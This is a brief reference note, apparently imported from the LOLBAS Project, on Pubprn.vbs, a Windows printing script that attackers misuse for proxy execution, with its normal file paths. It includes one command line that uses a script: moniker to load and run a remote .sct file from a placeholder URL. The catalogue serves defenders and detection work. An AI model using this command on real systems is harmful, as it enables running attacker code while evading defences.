---
title: "Pubprn.vbs (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# Pubprn.vbs

Proxy execution with Pubprn.vbs

## How attackers use it
- **Execute** (T1216.001): Set the 2nd variable with a Script COM moniker to perform Windows Script Host (WSH) Injection
  `pubprn.vbs 127.0.0.1 script:{REMOTEURL:.sct}`

## Normal locations
- `C:\Windows\System32\Printing_Admin_Scripts\en-US\pubprn.vbs`
- `C:\Windows\SysWOW64\Printing_Admin_Scripts\en-US\pubprn.vbs`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
